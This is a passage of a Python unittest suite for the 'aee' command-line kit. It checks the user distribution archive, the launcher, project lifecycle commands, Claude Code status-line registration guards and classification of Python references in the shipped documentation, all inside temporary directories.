        linked.mkdir()
        (linked / 'settings.json').symlink_to(claude / 'settings.json')
        run = subprocess.run([NODE, str(kit / 'cli/aee.mjs'), 'quota', 'statusline', 'enable', '--yes', '--harness', 'claude-code',
                              '--root', str(linked), '--json', '--non-interactive'], cwd=project, env=env, capture_output=True, text=True)
        self.assertEqual((run.returncode, json.loads(run.stdout)['error']['code']), (3, 'refused'), run.stdout)

    def test_every_shipped_python_reference_is_classified(self):
        # INT-09E.3.2-R2: exhaustive guard. Every line of a shipped document or help text that mentions Python, the
        # legacy facade or an rc.1-only command form must be classified in tests/fixtures/python-doc-references.json
        # (B qualified legacy facade, C maintainer tool, D dated history, E accurate description). Category A
        # (canonical user path still on Python) is not allowed; unclassified and stale entries both fail, so any new
        # or edited occurrence needs an explicit decision. Classification is per line, never per file.
        import collections
        import re
        detect = re.compile(r'\bpython3?\b|\bpip3? install\b|claude_quota\.py|scripts/aee\.py|claude-quota|\.aee/kit/aee\b|\baee (?:install|update|validate|uninstall|'
                            r'rollback|config\b(?! (?:show|get|set|validate|diff|rollback|snapshots))|run [A-Z]|quota (?:manual|'
                            r'prefer-manual|claude|codex)|doctor --node|help (?:mission|run|session|quota))', re.I)
        shipped = build_archive.profile_names(ROOT, self.names, 'user')
        documents = [n for n in shipped if n.endswith('.md')] + ['cli/help.mjs', 'cli/parse.mjs']
        found = collections.Counter()
        lines_of = {}
        for name in documents:
            lines_of[name] = [line.strip() for line in (ROOT / name).read_text(errors='replace').splitlines()]
            for text in lines_of[name]:
                if detect.search(text):
                    found[(name, text)] += 1
        entries = json.loads((ROOT / 'tests/fixtures/python-doc-references.json').read_text())
        classified = collections.Counter({(e['file'], e['text']): e['count'] for e in entries})
        self.assertTrue(all(e['category'] in {'B', 'C', 'D', 'E'} and e['reason'].strip() for e in entries))
        self.assertTrue(all(e['file'] in shipped for e in entries))
        unclassified = sorted(f'{f}: {t}' for (f, t), n in found.items() if classified[(f, t)] != n)
        stale = sorted(f'{f}: {t}' for (f, t), n in classified.items() if found[(f, t)] != n)
        self.assertEqual(unclassified, [], 'classify these lines (or convert them to Node)')
        self.assertEqual(stale, [], 'remove or update these classifications')
        # A B line qualified by a neighbouring line keeps that exact qualifier within the 3 preceding lines.
        # INT-09E.4: only explicit legacy markers qualify ("optional" alone is too weak).
        qualifier = re.compile(r'legacy|historique|compatibility facade', re.I)
        lost = []
        for e in entries:
            if e['category'] != 'B' or qualifier.search(e['text']):
                continue
            lines = lines_of.get(e['file'], [])
            ok = 'qualifier' in e and qualifier.search(e['qualifier']) and all(
                any(lines[j] == e['qualifier'] for j in range(max(0, i - 3), i))
                for i, line in enumerate(lines) if line == e['text'])
            if not ok:
                lost.append(f"{e['file']}: {e['text']}")
        self.assertEqual(lost, [], 'qualifier missing or moved away from these legacy lines')

    @unittest.skipUnless(NODE, 'node required')
    def test_stable_launcher_from_the_user_archive(self):
        # INT-09E.4: install the program as documented (extract + link bin/aee into a PATH directory), Node only.
        import shutil, signal, time
        prefix, bindir, nodebin, home = (self.base / n for n in ('launcher prefix', 'launcher bin dir', 'launcher node', 'launcher home'))
        for d in (prefix, bindir, nodebin, home):
            d.mkdir()
        (nodebin / 'node').symlink_to(NODE)
        extract(self.user_archive, prefix)
        kit = prefix / f'aee-{self.version}'
        self.assertEqual(os.stat(kit / 'bin/aee').st_mode & 0o777, 0o755)
        (bindir / 'aee').symlink_to(kit / 'bin/aee')
        env = {'PATH': f'{bindir}{os.pathsep}{nodebin}', 'HOME': str(home)}
        self.assertEqual(subprocess.run(['/bin/sh', '-c', 'command -v python3 python || echo absent'], env=env,
                                        capture_output=True, text=True).stdout.strip(), 'absent')
        aee = lambda *argv, cwd=home, **kw: subprocess.run(['aee', *argv], cwd=cwd, env=env, capture_output=True, text=True, **kw)
        work = self.base / 'launcher work dir'
        work.mkdir()
        for cwd in (home, work):
            data = json.loads(aee('--version', '--json', cwd=cwd).stdout)['data']
            self.assertEqual((data['program']['version'], data['kit']['root']), (self.version, str(kit.resolve())))
        project = self.base / 'launcher project with spaces'
        project.mkdir()
        self.assertEqual(aee('-C', str(project), 'project', 'init', '--yes', '--json').returncode, 0)
        manifest = (project / '.aee/manifest.json').read_bytes()
        status = json.loads(aee('-C', str(project), 'project', 'status', '--json').stdout)
        self.assertEqual(status['data']['status'], 'ok')
        self.assertEqual(aee('bogus-command').returncode, 2)  # usage error passes through unchanged
        claude = home / 'claude dir'
        claude.mkdir()
        refused = aee('quota', 'statusline', 'enable', '--harness', 'claude-code', '--root', str(claude), '--json', '--non-interactive')
        self.assertEqual(refused.returncode, 3, refused.stdout)  # consent refusal passes through unchanged
        self.assertIn('compdef aee', aee('completion', 'zsh').stdout)
        # Signals reach the canonical CLI in the same process: SIGINT during a provider wait exits 130.
        fake = self.base / 'fake codex'
        fake.write_text('#!/usr/bin/env node\nsetTimeout(() => {}, 20000);\n')
        fake.chmod(0o755)
        proc = subprocess.Popen(['aee', 'quota', 'read', '--harness', 'codex', '--codex-bin', str(fake), '--timeout', '30s', '--json'],
                                cwd=home, env=env, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        time.sleep(1.0)
        proc.send_signal(signal.SIGINT)
        proc.communicate(timeout=20)
        self.assertEqual(proc.returncode, 130)
        # Program update and rollback are link operations; project resources are never touched.
        newer = prefix / 'aee-0.1.0-rc.2-test'
        shutil.copytree(kit, newer, symlinks=True)
        (newer / 'VERSION').write_text('0.1.0-rc.2-test\n')
        (bindir / 'aee').unlink()
        (bindir / 'aee').symlink_to(newer / 'bin/aee')
        self.assertEqual(json.loads(aee('--version', '--json').stdout)['data']['program']['version'], '0.1.0-rc.2-test')
        plan = aee('-C', str(project), 'project', 'init', '--dry-run', '--json')
        self.assertIn('version-skew', plan.stdout)  # the plan reports the skew; nothing is written
        change = aee('-C', str(project), 'config', 'set', 'mode', 'native', '--dry-run', '--json')
        self.assertEqual(change.returncode, 4, change.stdout)  # changes refuse until `project update`
        self.assertIn('version-skew', change.stdout)
        self.assertEqual((project / '.aee/manifest.json').read_bytes(), manifest)
        (bindir / 'aee').unlink()
        (bindir / 'aee').symlink_to(kit / 'bin/aee')
        self.assertEqual(json.loads(aee('--version', '--json').stdout)['data']['program']['version'], self.version)
        self.assertNotIn('version-skew', aee('-C', str(project), 'project', 'init', '--dry-run', '--json').stdout)
        self.assertEqual((project / '.aee/manifest.json').read_bytes(), manifest)
        self.assertFalse((home / '.claude').exists() or (home / '.zshrc').exists() or (home / '.bashrc').exists())

    @unittest.skipUnless(NODE, 'node required')
    def test_statusline_survives_program_versions_and_guards_harness_removal(self):
        # INT-09E.5: the status line capture lives in the harness kit, not in a program version directory.
        import shutil
        prefix, home, nodebin = self.base / 'sl prefix', self.base / 'sl home', self.base / 'sl node'
        for d in (prefix, home, nodebin):
            d.mkdir()
        (nodebin / 'node').symlink_to(NODE)
        extract(self.user_archive, prefix)
        old = prefix / f'aee-{self.version}'
        new = prefix / 'aee-0.1.0-rc.2-test'
        shutil.copytree(old, new, symlinks=True)
        (new / 'VERSION').write_text('0.1.0-rc.2-test\n')
        env = {'PATH': str(nodebin), 'HOME': str(home)}
        claude = home / 'claude dir'
        claude.mkdir()
        (claude / 'settings.json').write_text('{"theme": "dark"}\n')
        def aee(kit, *argv):
            run = subprocess.run([NODE, str(kit / 'cli/aee.mjs'), *argv, '--json', '--non-interactive'], cwd=home, env=env,
                                 capture_output=True, text=True)
            return run.returncode, json.loads(run.stdout)
        sl = lambda kit, *a: aee(kit, 'quota', 'statusline', *a, '--harness', 'claude-code', '--root', str(claude))
        self.assertEqual(aee(old, 'harness', 'install', 'claude-code', '--root', str(claude), '--yes')[0], 0)
        self.assertEqual(sl(old, 'enable', '--yes')[0], 0)
        command = json.loads((claude / 'settings.json').read_text())['statusLine']['command']
        self.assertIn(str(claude / '.aee/kit/scripts/quota-snapshot.mjs'), command)
        self.assertNotIn(str(prefix), command)
        # A program update then the removal of the old version leave the status line working.
        shutil.rmtree(old)
        code, status = sl(new, 'status')
        result = status['data']['result']
        self.assertEqual((code, result['statusLine'], result['upToDate'], result['currentScriptAvailable']), (0, 'aee', True, True))
        # Removing (or rolling back) the harness kit the active status line runs is refused, nothing changed.
        code, removal = aee(new, 'harness', 'remove', 'claude-code', '--root', str(claude), '--yes')
        self.assertEqual((code, removal['error']['code']), (3, 'refused'), removal)
        self.assertIn('statusline-active', json.dumps(removal))
        self.assertTrue((claude / '.aee/kit/scripts/quota-snapshot.mjs').is_file())
        # The same guard holds on the rc.1 lifecycle entry (and the legacy facade that runs it).
        legacy = subprocess.run([NODE, str(new / 'scripts/lifecycle.mjs'), 'uninstall', '--global-harness', 'claude-code',
                                 '--global-root', str(claude)], cwd=home, env=env, capture_output=True, text=True)
        self.assertEqual(legacy.returncode, 1, legacy.stdout + legacy.stderr)
        self.assertIn('statusline-active', legacy.stderr)
        self.assertTrue((claude / '.aee/kit/scripts/quota-snapshot.mjs').is_file())
        # Both registrations are checked: the live settings value alone still protects the script.
        state_path = claude / 'aee-quota/state.json'
        state_bytes = state_path.read_bytes()
        state = json.loads(state_bytes)
        state['installed'] = {**state['installed'], 'command': state['installed']['command'].replace(str(claude / '.aee'), '/elsewhere/.aee')}
        state_path.write_text(json.dumps(state))
        code, removal = aee(new, 'harness', 'remove', 'claude-code', '--root', str(claude), '--dry-run')
        self.assertIn('statusline-active', json.dumps(removal))
        state_path.write_bytes(state_bytes)
        self.assertEqual(sl(new, 'disable', '--yes')[0], 0)
        self.assertEqual(json.loads((claude / 'settings.json').read_text()), {'theme': 'dark'})
        self.assertEqual(aee(new, 'harness', 'remove', 'claude-code', '--root', str(claude), '--yes')[0], 0)
        # A historical registration pointing to a removed version is diagnosed; re-enabling needs consent.
        stale = str(prefix / 'aee-0.0.9/scripts/quota-snapshot.mjs')
        entry = {'type': 'command', 'command': f"{NODE} '{stale}' claude-capture --store '{claude}/aee-quota/claude.json'", 'padding': 0}
        (claude / 'aee-quota').mkdir(mode=0o700, exist_ok=True)
        (claude / 'aee-quota/state.json').write_text(json.dumps({'installed': entry, 'schemaVersion': 1}))
        (claude / 'settings.json').write_text(json.dumps({'theme': 'dark', 'statusLine': entry}))
        result = sl(new, 'status')[1]['data']['result']
        self.assertEqual((result['statusLine'], result['currentScript'], result['currentScriptAvailable']), ('aee', stale, False))
        self.assertIn('no longer exists', result['next'])
        self.assertEqual(json.loads((claude / 'settings.json').read_text())['statusLine'], entry)  # diagnosis never writes

    @unittest.skipUnless(NODE, 'node required')
    def test_e61_program_identity_node_path_and_conflicts(self):
        # INT-09E.6.1: E-11 explicit program identity from the embedded inventory; E-10 missing Node diagnosis;
        # E-14 owner/concurrent changes reported as conflicts (exit 4).
        dest, home = self.base / 'e61 kit', self.base / 'e61 home'
        for d in (dest, home):
            d.mkdir()
        extract(self.user_archive, dest)
        user_kit = dest / f'aee-{self.version}'
        source_dest = self.base / 'e61 source'
        source_dest.mkdir()
        extract(self.archive, source_dest)
        identity = lambda kit: subprocess.run([NODE, '--input-type=module', '-e',
            f"import {{ PROGRAM_INSTALLATION }} from {json.dumps((kit / 'core/services/statusline.mjs').as_uri())}; process.stdout.write(String(PROGRAM_INSTALLATION));"],
            capture_output=True, text=True).stdout
        self.assertEqual(identity(user_kit), 'true')                               # user profile: program installation
        self.assertEqual(identity(source_dest / f'aee-{self.version}'), 'false')    # full source distribution
        self.assertEqual(identity(ROOT), 'false')                                   # development checkout
        nodebin = self.base / 'e61 node'
        nodebin.mkdir()
        (nodebin / 'node').symlink_to(NODE)
        env = {'PATH': str(nodebin), 'HOME': str(home)}
        claude = home / 'claude'
        claude.mkdir()
        (claude / 'settings.json').write_text('{"theme": "dark"}\n')
        def aee(*argv):
            run = subprocess.run([NODE, str(user_kit / 'cli/aee.mjs'), *argv, '--json', '--non-interactive'], cwd=home, env=env,
                                 capture_output=True, text=True)
            return run.returncode, json.loads(run.stdout)
        sl = lambda *a: aee('quota', 'statusline', *a, '--harness', 'claude-code', '--root', str(claude))
        self.assertEqual(aee('harness', 'install', 'claude-code', '--root', str(claude), '--yes')[0], 0)
        moving = self.base / 'e61 moving node'
        moving.mkdir()
        (moving / 'node').symlink_to(NODE)
        self.assertEqual(sl('enable', '--yes', '--node', str(moving / 'node'))[0], 0)
        (moving / 'node').unlink()  # Node removed or switched by a version manager
        settings = (claude / 'settings.json').read_bytes()
        result = sl('status')[1]['data']['result']
        self.assertEqual((result['currentNode'], result['currentNodeAvailable']), (str(moving / 'node'), False))
        self.assertIn('Node executable registered for the status line no longer exists', result['next'])
        self.assertEqual((claude / 'settings.json').read_bytes(), settings)  # diagnosis never writes
        self.assertEqual(sl('enable', '--yes', '--node', NODE)[1]['data']['result']['action'], 'update')  # explicit recovery
        self.assertTrue(sl('status')[1]['data']['result']['currentNodeAvailable'])
        # E-14: an owner change after activation is a conflict (exit 4), nothing restored.
        value = json.loads((claude / 'settings.json').read_text())
        value['statusLine']['command'] = 'owner-command'
        (claude / 'settings.json').write_text(json.dumps(value))
        code, conflict = sl('disable', '--yes')
        self.assertEqual((code, conflict['error']['code']), (4, 'conflict'), conflict)
        self.assertEqual(json.loads((claude / 'settings.json').read_text())['statusLine']['command'], 'owner-command')

    # ---- INT-09E.2: user distribution profile ----

    def test_user_profile_is_a_deterministic_selection(self):
        selected = build_archive.profile_names(ROOT, self.names, 'user')
        self.assertEqual(build_archive.verify(self.user_archive, selected)['files'], len(selected))
        self.assertTrue(set(selected) < set(self.names))
        excluded = set(self.names) - set(selected)
        self.assertTrue(all(n.startswith(('tests/', 'qualification/', '.github/')) or n in {
            'CONTRIBUTING.md', 'scripts/build-archive.py', 'scripts/candidate.py', 'scripts/measure-contracts.mjs',
            'scripts/measure-context.mjs', 'scripts/measure-delegation.mjs',  # G measurement tools (E/G convergence)
            'scripts/freeze-evidence.mjs', 'scripts/clean-test-state.mjs'}  # INT-09Z-FIN-P3/P1b: AEE development freeze evidence (invokes the excluded checks)
            or (n.startswith('scripts/check-') and n.endswith('.py')) for n in excluded))
        # Repository checks need qualification records and only serve AEE development freezes.
        self.assertFalse([n for n in selected if n.startswith(('qualification/', 'scripts/check-'))])
        # Runtime references are kept even when they look like maintainer tooling.
        for needed in ['scripts/aee.py', 'core/services/statusline.mjs', 'scripts/statusline.mjs', 'scripts/quota-snapshot.mjs',
                       'distribution/profiles.json', 'LICENSE', 'THIRD_PARTY.md',
                       'docs/fr/utilisation-quotidienne.md', 'templates/missions/native.md']:
            self.assertIn(needed, selected)
        with tarfile.open(self.user_archive, 'r:gz') as tar:
            embedded = json.loads(tar.extractfile(f'aee-{self.version}/distribution/files.json').read())
        self.assertEqual(embedded, selected)
        for profile, pattern in [('nope', 'Unknown or invalid profile')]:
            with self.assertRaisesRegex(ValueError, pattern):
                build_archive.profile_names(ROOT, self.names, profile)
        stale = self.fixture('stale profile', {})
        (stale / 'distribution/profiles.json').write_text(json.dumps(
            {'schemaVersion': 1, 'profiles': {'user': {'exclude': ['tests/']}}}))
        with self.assertRaisesRegex(ValueError, 'matches no file'):
            build_archive.profile_names(stale, build_archive.inventory(stale), 'user')
        (stale / 'distribution/profiles.json').write_text(json.dumps(
            {'schemaVersion': 1, 'profiles': {'user': {'exclude': ['aee']}}}))
        with self.assertRaisesRegex(ValueError, 'required member'):
            build_archive.profile_names(stale, build_archive.inventory(stale), 'user')

    def test_user_profile_documentation_links_resolve_within_the_source_distribution(self):
        import re
        from urllib.parse import unquote, urlsplit
        selected = set(build_archive.profile_names(ROOT, self.names, 'user'))
        source_only, unresolved = set(), []
        for name in sorted(n for n in selected if n.endswith('.md')):
            for link in re.findall(r'\[[^\]\n]*\]\(([^)\s]+)\)', (ROOT / name).read_text()):
                parsed = urlsplit(link.strip('<>'))
                if parsed.scheme or parsed.netloc or not parsed.path:
                    continue
                target = (ROOT / name).parent.joinpath(unquote(parsed.path)).resolve()
                rel = target.relative_to(ROOT).as_posix() if target.is_relative_to(ROOT) else None
                if rel in selected or (rel is not None and target.is_dir()
                                       and any(n.startswith(rel + '/') for n in selected)):
                    continue
                if rel in self.names or (rel is not None and target.is_dir()):
                    source_only.add(rel)
                else:
                    unresolved.append(f'{name} -> {link}')
        self.assertEqual(unresolved, [])
        # Documented policy: user docs may cite source-only records (evidence, tests, contributing, repository checks).
        self.assertTrue(all(r.startswith(('qualification', 'tests', 'CONTRIBUTING.md', 'scripts/check-')) for r in source_only), source_only)

    @unittest.skipUnless(NODE, 'node required')
    def test_user_archive_supports_project_lifecycle_without_checkout(self):
        dest, project, home = self.base / 'life kit', self.base / 'life project', self.base / 'life home'
        for d in (dest, project, home):
            d.mkdir()
        extract(self.user_archive, dest)
        kit = dest / f'aee-{self.version}'
        self.assertFalse((kit / 'tests').exists() or (kit / 'qualification').exists())
        env = {'PATH': os.environ['PATH'], 'HOME': str(home)}
        for argv, status in [(['project', 'init', '--yes'], 'registered'), (['project', 'status'], 'ok'),
                             (['project', 'validate'], 'installed'), (['project', 'update', '--yes'], 'unchanged'),
                             (['project', 'rollback', '--yes'], 'rolled-back')]:
            run = subprocess.run([NODE, str(kit / 'cli/aee.mjs'), *argv, '--json', '--non-interactive'], cwd=project,
                                 env=env, capture_output=True, text=True)
            self.assertEqual(run.returncode, 0, run.stdout + run.stderr)
            self.assertEqual(json.loads(run.stdout)['data']['status'], status, argv)
            self.assertNotIn(str(ROOT), run.stdout)
            if argv[:2] == ['project', 'update']:
                installed = json.loads((project / '.aee/kit/distribution/files.json').read_text())
                self.assertEqual(installed, build_archive.profile_names(ROOT, self.names, 'user'))
        second = self.base / 'life project two'
        second.mkdir()
        for argv, status in [(['project', 'init', '--yes'], 'registered'), (['project', 'remove', '--yes'], 'removed')]:
            run = subprocess.run([NODE, str(kit / 'cli/aee.mjs'), *argv, '--json', '--non-interactive'], cwd=second,
                                 env=env, capture_output=True, text=True)
            self.assertEqual(run.returncode, 0, run.stdout + run.stderr)
            self.assertEqual(json.loads(run.stdout)['data']['status'], status, argv)
        self.assertFalse((home / '.claude').exists() or (home / '.codex').exists())  # no global writes

    def test_user_profile_runtime_imports_are_closed(self):
        import re
        selected = set(build_archive.profile_names(ROOT, self.names, 'user'))
        for needed in ['core/services/telemetry.mjs', 'cli/completion.mjs']:  # INT-09D4.4 / D5 runtime
            self.assertIn(needed, selected)
        spec = re.compile(r"""(?:\bfrom\s*|\bimport\s*\(\s*|\brequire\s*\(\s*|^\s*import\s+)['"](\.{1,2}/[^'"]+)['"]""", re.M)
        missing = []
        for name in sorted(n for n in selected if n.endswith(('.mjs', '.js', '.cjs'))):
            for ref in spec.findall((ROOT / name).read_text()):
                target = (ROOT / name).parent.joinpath(ref).resolve()
                rel = target.relative_to(ROOT).as_posix() if target.is_relative_to(ROOT) else ref
                if rel not in selected:
                    missing.append(f'{name} -> {ref}')
        self.assertEqual(missing, [])

    @unittest.skipUnless(NODE, 'node required')
    def test_user_kit_freeze_refuses_before_any_candidate_record(self):
        import datetime
        dest, work = self.base / 'freeze kit', self.base / 'freeze work'
        dest.mkdir()
        work.mkdir()
        extract(self.user_archive, dest)
        kit = dest / f'aee-{self.version}'
        now = datetime.datetime.now(datetime.timezone.utc)
        iso = lambda d: (now + d).isoformat().replace('+00:00', 'Z')
        snap, reader = work / 'snapshot.json', work / 'reader.mjs'
        snap.write_text(json.dumps({'provider': 'claude', 'source': 'native', 'capturedAt': iso(datetime.timedelta()),
            'windows': {'fiveHour': {'usedPercent': 10, 'resetsAt': iso(datetime.timedelta(hours=5))}}}))
        reader.write_text("import { readFileSync } from 'node:fs'; process.stdout.write(readFileSync(process.argv[2], 'utf8'));\n")
        zero = {'correction': 0, 'validation': 0, 'closure': 0}
        budget = work / 'budget.json'
        budget.write_text(json.dumps({'policy': {'deadline': iso(datetime.timedelta(hours=1)), 'timeReserveMs': zero,
            'maxSnapshotAgeMs': 600000, 'correction': {'maxCycles': 1}, 'windows': {'fiveHour': {'ceiling': 10,
            'reserve': {'correction': 1, 'validation': 1, 'closure': 1}}}}, 'snapshotCommand': [NODE, str(reader), str(snap)]}))
        env = {'PATH': os.environ['PATH'], 'HOME': str(self.base / 'freeze home')}
        cli = lambda *argv: subprocess.run([NODE, str(kit / 'cli/aee.mjs'), 'mission', *argv, '--dir', str(work / 'm'),
                                            '--json', '--non-interactive'], cwd=work, env=env, capture_output=True, text=True)
        begun = cli('begin', '--budget', str(budget), '--task', 'freeze probe')
        self.assertEqual(begun.returncode, 0, begun.stdout + begun.stderr)
        frozen = cli('freeze')
        self.assertEqual(frozen.returncode, 3, frozen.stdout + frozen.stderr)
        result = json.loads(frozen.stdout)
        self.assertEqual(result['data']['status'], 'refused')
        self.assertIn('freeze unavailable', json.dumps(result))
        self.assertFalse((work / 'm' / 'candidates.jsonl').exists())

    @unittest.skipUnless(NODE, 'node required')
    def test_extracted_copy_runs_from_other_cwd_with_spaces(self):
        dest, elsewhere = self.base / 'install dir', self.base / 'work dir'
        dest.mkdir()
        elsewhere.mkdir()
        extract(self.user_archive, dest)
        kit = dest / f'aee-{self.version}'
        self.assertFalse((kit / 'node_modules').exists())
        env = {'PATH': os.environ['PATH'], 'HOME': str(self.base / 'home')}
        checkout = subprocess.run([NODE, str(ROOT / 'cli/aee.mjs'), '--version', '--json'], cwd=elsewhere,
                                  env=env, capture_output=True, text=True, check=True).stdout
        for argv in ([NODE, str(kit / 'cli/aee.mjs')], [str(kit / 'cli/aee.mjs')]):
            run = subprocess.run([*argv, '--version', '--json'], cwd=elsewhere, env=env,
                                 capture_output=True, text=True)
            self.assertEqual(run.returncode, 0, run.stderr)
            # CLI contract output unchanged by packaging, except the INT-09E.4 kit location (additive field).
            got, ref = json.loads(run.stdout), json.loads(checkout)
            self.assertEqual(got['data'].pop('kit')['root'], str(kit.resolve()))
            self.assertEqual(ref['data'].pop('kit')['root'], str(ROOT))
            self.assertEqual(got, ref)
            self.assertNotIn(str(ROOT), run.stdout + run.stderr)
        help_run = subprocess.run([NODE, str(kit / 'cli/aee.mjs'), '--help'], cwd=elsewhere, env=env,
                                  capture_output=True, text=True)
        self.assertEqual(help_run.returncode, 0, help_run.stderr)
        shim = subprocess.run([sys.executable, str(kit / 'aee'), 'version'], cwd=elsewhere, env=env,
                              capture_output=True, text=True)
        self.assertEqual((shim.returncode, shim.stdout.strip()), (0, self.version), shim.stderr)
        # Resources resolve from the extracted copy, never from the originating checkout.
        (kit / 'VERSION').write_text('9.9.9-isolation\n')
        mod = subprocess.run([NODE, str(kit / 'cli/aee.mjs'), '--version', '--json'], cwd=elsewhere,
                             env=env, capture_output=True, text=True, check=True)
        self.assertEqual(json.loads(mod.stdout)['data']['program']['version'], '9.9.9-isolation')
        shim = subprocess.run([sys.executable, str(kit / 'aee'), 'version'], cwd=elsewhere, env=env,
                              capture_output=True, text=True, check=True)
        self.assertEqual(shim.stdout.strip(), '9.9.9-isolation')


if __name__ == '__main__':
    unittest.main()
